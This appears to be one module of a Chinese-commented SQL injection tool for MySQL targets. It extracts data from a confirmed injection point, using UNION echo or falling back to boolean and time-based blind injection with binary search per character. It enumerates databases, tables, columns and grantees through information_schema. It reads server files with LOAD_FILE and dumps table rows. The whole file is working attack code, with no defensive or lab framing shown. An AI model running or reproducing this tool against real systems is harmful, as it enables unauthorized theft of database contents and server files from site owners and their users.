"""在已确认的注入点上提取数据。

优先使用 UNION 回显；不支持时自动退化成布尔盲注（逐字符二分）。
"""

from __future__ import annotations

from .client import Target
from .payloads import Payloads, hexstr, is_safe_identifier

#: 多列拼接使用的分隔符（0x1f = 单元分隔符，几乎不会出现在数据里）
SEP_HEX = "0x1f"
SEP_CHAR = "\x1f"

INFO_FIELDS = (
    ("数据库名", "DATABASE()"),
    ("数据库版本", "@@version"),
    ("当前用户", "CURRENT_USER()"),
    ("数据库主机", "@@hostname"),
)


# --------------------------------------------------------------------------
# 名称处理
# --------------------------------------------------------------------------
_QUOTES = "`'\"[] "


def normalize_name(value: str | None) -> str:
    """把提取到的库名/表名清洗干净，去掉首尾空白、引号、反引号和不可见字符。"""
    if not value:
        return ""
    text = "".join(ch for ch in str(value) if ch.isprintable())
    text = text.strip(_QUOTES)
    # 少数情况下 union 回显会带上前缀标签，这里只保留合法标识符字符
    return text


def _schema_expr(database: str | None) -> str:
    """库名的 SQL 表达式：默认用当前库，指定则用十六进制字面量。"""
    if database:
        return hexstr(database)
    return "DATABASE()"


def _schema_candidates(database: str | None) -> list[str]:
    """库名条件的候选顺序。

    先按显式/提取到的库名（十六进制字面量，不受引号转义影响），
    再退回服务端的 ``DATABASE()``——它是数据库自己给出的真相，
    即使客户端提取的名字有大小写或不可见字符差异也能命中。
    """
    candidates: list[str] = []
    name = normalize_name(database)
    if name:
        candidates.append(hexstr(name))
    candidates.append("DATABASE()")
    candidates.append("SCHEMA()")
    unique: list[str] = []
    for item in candidates:
        if item and item not in unique:
            unique.append(item)
    return unique


def _table_froms(table: str, database: str | None) -> list[str]:
    """表名的 FROM 候选：先带库名前缀，再退回裸表名。"""
    forms: list[str] = []
    name = normalize_name(database)
    if name:
        forms.append(_qualified(table, name))
    forms.append(table)
    return forms


def _split_names(raw: str | None) -> list[str]:
    return [name.strip() for name in (raw or "").split(",") if name.strip()]


def _as_int(value) -> int | None:
    try:
        return int(str(value).strip())
    except (TypeError, ValueError):
        return None


def _enumerate_names(
    extractor: Extractor,
    from_clause: str,
    column: str,
    limit: int = 256,
) -> list[str]:
    """不依赖 GROUP_CONCAT 的逐行枚举。

    这里的子句会被拼到 ``UNION SELECT`` 之后，因此排序只能用输出列序号
    ``ORDER BY 1``。写成表字段名（例如 ``ORDER BY table_name``）会被 MySQL
    判成 ``Unknown column 'table_name' in 'order clause'``——这是之前
    表名枚举失败的真正原因。
    """
    total = _as_int(extractor.scalar("COUNT(*)", from_clause))
    if total is None or total <= 0:
        return []
    for suffix in ("ORDER BY 1 LIMIT 1 OFFSET {n}", "LIMIT 1 OFFSET {n}"):
        names: list[str] = []
        for offset in range(min(total, limit)):
            value = extractor.scalar(
                column, f"{from_clause} " + suffix.format(n=offset)
            )
            if not value:
                break
            cleaned = value.strip()
            if cleaned:
                names.append(cleaned)
        if names:
            return names
    return []


def _report_enumeration_failure(extractor: Extractor, what: str) -> None:
    """枚举彻底失败时，回放最近的探针，便于一眼定位问题。"""
    console = getattr(extractor, "console", None)
    if console is None:
        return
    console.warn(f"{what}枚举失败：GROUP_CONCAT 与逐行枚举都没取到数据")
    trace = getattr(extractor, "trace", None) or []
    if not trace:
        console.warn("  没有可用的探针记录（可能走了盲注分支）")
        return
    console.warn("  最近几次探针：")
    for item in trace[-6:]:
        payload = str(item.get("payload", ""))
        if len(payload) > 170:
            payload = payload[:167] + "..."
        rows = item.get("rows") or []
        errors = item.get("errors") or []
        if errors:
            console.warn(f"    [报错] {payload}")
            console.warn(f"           -> {errors[0][:200]}")
        elif rows:
            console.warn(f"    [{len(rows)} 行] {payload}")
            console.warn(f"           -> {rows[:1]!r}")
        else:
            size = item.get("size", 0)
            console.warn(f"    [空 回显{size}B] {payload}")


def _qualified(table: str, database: str | None) -> str:
    return f"{database}.{table}" if database else table


class Extractor:
    """把"取一个标量值"抽象成一次请求。"""

    #: 字符串表达式包装候选。UNION 时若与页面列排序规则不一致，
    #: MySQL 会抛 ``Illegal mix of collations``，导致"查询成功但无回显"。
    STRING_WRAPPERS = (
        "{}",
        "CONVERT({} USING utf8mb4)",
        "CONVERT({} USING utf8)",
        "CONVERT({} USING latin1)",
        "CONVERT({} USING binary)",
    )

    def __init__(
        self,
        target: Target,
        payloads: Payloads,
        technique: str,
        console,
        max_blind_len: int = 512,
        sleep_seconds: float = 5.0,
    ) -> None:
        self.target = target
        self.payloads = payloads
        self.technique = technique
        self.console = console
        self.max_blind_len = max_blind_len
        self.sleep_seconds = sleep_seconds
        self.time_based = technique == "time"
        #: 当前生效的表达式包装模板
        self.expr_template = "{}"
        self._calibrated = False
        #: 最近一次标量提取的原始结果，枚举失败时用来打印诊断信息
        self.last_result = None
        #: 最近的探针记录（payload / 回显行 / 报错），失败时回放
        self.trace: list[dict] = []

    # -- 排序规则对齐 --------------------------------------------------
    def calibrate(self) -> None:
        """用连接的排序规则包装表达式，避免 UNION 的 collation 冲突。"""
        if self._calibrated:
            return
        self._calibrated = True
        if self.technique != "union":
            return
        value = self._scalar_once("@@collation_connection", None, "{}")
        if not value:
            return
        name = value.strip()
        charset = name.split("_")[0] if "_" in name else ""
        if charset and name:
            self.expr_template = f"CONVERT({{}} USING {charset}) COLLATE {name}"
            self.console.debug(f"排序规则对齐: {self.expr_template}")

    # -- 统一入口 ------------------------------------------------------
    def scalar(self, expr: str, from_clause: str | None = None) -> str | None:
        self.calibrate()
        self.last_result = None
        if self.technique == "union":
            value = self._scalar_once(expr, from_clause, self.expr_template)
            if value is not None:
                return value
            # 换个包装再试（collation 冲突 / 类型不兼容时的降级）
            for template in self.STRING_WRAPPERS:
                if template == self.expr_template:
                    continue
                value = self._scalar_once(expr, from_clause, template)
                if value is not None:
                    self.expr_template = template
                    self.console.debug(f"表达式包装切换为: {template}")
                    return value
            return None
        value = self.blind(expr, from_clause)
        return value or None

    def _scalar_once(
        self, expr: str, from_clause: str | None, template: str
    ) -> str | None:
        wrapped = template.format(expr)
        payload = self.payloads.union([wrapped], from_clause)
        result = self.target.result(payload)
        self.last_result = result
        self.trace.append(
            {
                "payload": payload,
                "rows": list(result.rows),
                "errors": list(result.errors),
                "size": len(result.text or ""),
            }
        )
        del self.trace[:-40]
        if result.errors:
            self.console.debug(f"提取失败({expr}): {result.errors[0][:120]}")
            return None
        for row in result.rows:
            if row[0]:
                return row[0]
        return None

    # -- 布尔盲注 ------------------------------------------------------
    def _is_true(self, condition: str) -> bool:
        if self.time_based:
            result = self.target.result(
                self.payloads.time_condition(condition, self.sleep_seconds)
            )
            return result.elapsed >= self.sleep_seconds * 0.6 and not result.errors
        result = self.target.result(self.payloads.boolean(condition))
        return bool(result.rows) and not result.errors

    def _blind_length(self, inner: str) -> int:
        length = 0
        step = 8
        while length < self.max_blind_len and self._is_true(
            f"LENGTH(({inner}))>{length + step - 1}"
        ):
            length += step
        while length < self.max_blind_len and self._is_true(
            f"LENGTH(({inner}))>{length}"
        ):
            length += 1
        return min(length, self.max_blind_len)

    def _blind_char(self, inner: str, position: int) -> str:
        low, high = 0, 127
        while low < high:
            middle = (low + high) // 2
            if self._is_true(f"ASCII(SUBSTR(({inner}),{position},1))>{middle}"):
                low = middle + 1
            else:
                high = middle
        return chr(low) if 0 < low < 128 else ""

    def blind(self, expr: str, from_clause: str | None = None, progress: bool = True) -> str:
        inner = f"SELECT {expr}"
        if from_clause:
            inner += f" FROM {from_clause}"
        length = self._blind_length(inner)
        if length <= 0:
            return ""
        if progress:
            self.console.debug(f"布尔盲注 {expr}: 长度 {length}")
        chars = []
        for position in range(1, length + 1):
            chars.append(self._blind_char(inner, position))
            if progress and position % 8 == 0:
                self.console.debug(f"  ... {''.join(chars)}")
        return "".join(chars)


# --------------------------------------------------------------------------
# 结构探测
# --------------------------------------------------------------------------
def gather_info(extractor: Extractor) -> dict[str, str]:
    info: dict[str, str] = {}
    for label, expr in INFO_FIELDS:
        value = extractor.scalar(expr)
        cleaned = normalize_name(value)
        if cleaned:
            info[label] = cleaned
        elif value:
            info[label] = value.strip()
    return info


def schema_metadata(extractor: Extractor, database: str) -> dict[str, str]:
    """当前库的字符集 / 排序规则，用于确认确实是目标的那个库。"""
    value = extractor.scalar(
        "CONCAT_WS(0x1f, default_character_set_name, default_collation_name)",
        f"information_schema.schemata WHERE schema_name={hexstr(database)}",
    )
    if not value:
        return {}
    parts = value.split(SEP_CHAR)
    meta: dict[str, str] = {}
    if len(parts) > 0 and parts[0]:
        meta["字符集"] = parts[0]
    if len(parts) > 1 and parts[1]:
        meta["排序规则"] = parts[1]
    return meta


def count_tables(extractor: Extractor, database: str | None = None) -> int | None:
    for schema in _schema_candidates(database):
        value = extractor.scalar(
            "COUNT(*)", f"information_schema.tables WHERE table_schema={schema}"
        )
        try:
            total = int(str(value).strip())
        except (TypeError, ValueError):
            continue
        if total > 0:
            return total
    return None


def database_exists(extractor: Extractor, database: str) -> bool:
    """直接查 information_schema 确认库名，避免 GROUP_CONCAT 截断造成的误判。"""
    cleaned = normalize_name(database)
    if not cleaned:
        return False
    value = extractor.scalar(
        "COUNT(*)", f"information_schema.schemata WHERE schema_name={hexstr(cleaned)}"
    )
    try:
        return int(str(value).strip()) > 0
    except (TypeError, ValueError):
        return False


def list_databases(extractor: Extractor) -> list[str]:
    raw = extractor.scalar("GROUP_CONCAT(schema_name)", "information_schema.schemata")
    return [name.strip() for name in (raw or "").split(",") if name.strip()]


def list_grantees(extractor: Extractor) -> list[str]:
    """从 information_schema 里看当前数据库账号被授权的对象。"""
    raw = extractor.scalar(
        "GROUP_CONCAT(DISTINCT grantee)", "information_schema.user_privileges"
    )
    return [name.strip() for name in (raw or "").split(",") if name.strip()]


def read_file(extractor: Extractor, path: str, limit: int = 300) -> str | None:
    """用 LOAD_FILE 读取服务器文件，需要 FILE 权限且 secure_file_priv 允许。"""
    value = extractor.scalar(f"LOAD_FILE({hexstr(path)})")
    if not value:
        return None
    return value[:limit]


def list_tables(extractor: Extractor, database: str | None = None) -> list[str]:
    wheres = [
        f"information_schema.tables WHERE table_schema={schema}"
        for schema in _schema_candidates(database)
    ]
    # 方案一：GROUP_CONCAT（一次请求搞定，最长 1024 字节）
    for where in wheres:
        names = _split_names(extractor.scalar("GROUP_CONCAT(table_name)", where))
        if names:
            extractor.console.debug(f"表枚举命中: {where}")
            return names
    # 方案二：逐行枚举，完全绕开 GROUP_CONCAT
    for where in wheres:
        names = _enumerate_names(extractor, where, "table_name")
        if names:
            extractor.console.debug(f"表枚举命中（逐行）: {where}")
            return names
    _report_enumeration_failure(extractor, "表名")
    return []


def list_columns(extractor: Extractor, table: str, database: str | None = None) -> list[str]:
    if not is_safe_identifier(table):
        raise ValueError(f"非法表名: {table!r}")
    wheres = [
        f"information_schema.columns WHERE table_schema={schema} "
        f"AND table_name={hexstr(table)}"
        for schema in _schema_candidates(database)
    ]
    for where in wheres:
        names = _split_names(
            extractor.scalar("GROUP_CONCAT(column_name ORDER BY ordinal_position)", where)
        )
        if names:
            return names
    for where in wheres:
        names = _enumerate_names(extractor, where, "column_name")
        if names:
            return names
    _report_enumeration_failure(extractor, f"表 {table} 的字段")
    return []


def describe_table(
    extractor: Extractor, table: str, database: str | None = None
) -> list[dict[str, str]]:
    """逐列取名字、类型、是否可空、键类型（字段级精度，不受分隔符干扰）。"""
    if not is_safe_identifier(table):
        raise ValueError(f"非法表名: {table!r}")
    for schema in _schema_candidates(database):
        where = (
            f"information_schema.columns WHERE table_schema={schema} "
            f"AND table_name={hexstr(table)}"
        )
        total = extractor.scalar("COUNT(*)", where)
        try:
            total_int = int(str(total).strip())
        except (TypeError, ValueError):
            continue
        if total_int <= 0:
            continue
        described: list[dict[str, str]] = []
        for position in range(1, total_int + 1):
            value = extractor.scalar(
                "CONCAT_WS(0x1f, column_name, column_type, is_nullable, column_key)",
                f"{where} AND ordinal_position={position}",
            )
            if not value:
                continue
            parts = value.split(SEP_CHAR)
            described.append(
                {
                    "name": parts[0] if len(parts) > 0 else "",
                    "type": parts[1] if len(parts) > 1 else "",
                    "nullable": parts[2] if len(parts) > 2 else "",
                    "key": parts[3] if len(parts) > 3 else "",
                }
            )
        if described:
            return described
    _report_enumeration_failure(extractor, f"表 {table} 的字段结构")
    return []


def count_rows(extractor: Extractor, table: str, database: str | None = None) -> int | None:
    if not is_safe_identifier(table):
        raise ValueError(f"非法表名: {table!r}")
    for from_clause in _table_froms(table, database):
        value = extractor.scalar("COUNT(*)", from_clause)
        try:
            return int(str(value).strip())
        except (TypeError, ValueError):
            continue
    return None


def dump_table(
    extractor: Extractor,
    table: str,
    columns: list[str] | None = None,
    limit: int = 10,
    database: str | None = None,
) -> list[dict[str, str]]:
    """逐行导出（每行一次请求），避免 group_concat 的长度限制。"""
    if not is_safe_identifier(table):
        raise ValueError(f"非法表名: {table!r}")
    columns = columns or list_columns(extractor, table, database)
    usable = [column for column in columns if is_safe_identifier(column)][:8]
    if not usable:
        return []
    expr = "CONCAT_WS(" + SEP_HEX + ", " + ", ".join(usable) + ")"

    # 先用第一行试出可用的 FROM 形式（带库名 / 裸表名）
    from_clause = _table_froms(table, database)[0]
    first_value = None
    for candidate in _table_froms(table, database):
        value = extractor.scalar(expr, f"{candidate} LIMIT 1 OFFSET 0")
        if value:
            from_clause, first_value = candidate, value
            break
    if not first_value:
        extractor.console.warn(f"表 {table} 导不出数据（CONCAT_WS 取值为空）")
        return []

    def _to_row(value: str) -> dict[str, str]:
        parts = value.split(SEP_CHAR)
        return {
            name: (parts[index] if index < len(parts) else "")
            for index, name in enumerate(usable)
        }

    rows: list[dict[str, str]] = [_to_row(first_value)]
    for offset in range(1, max(1, limit)):
        value = extractor.scalar(expr, f"{from_clause} LIMIT 1 OFFSET {offset}")
        if not value:
            break
        rows.append(_to_row(value))
    return rows


__all__ = [
    "Extractor",
    "count_rows",
    "count_tables",
    "database_exists",
    "describe_table",
    "dump_table",
    "gather_info",
    "list_columns",
    "list_databases",
    "list_grantees",
    "list_tables",
    "normalize_name",
    "read_file",
    "schema_metadata",
]
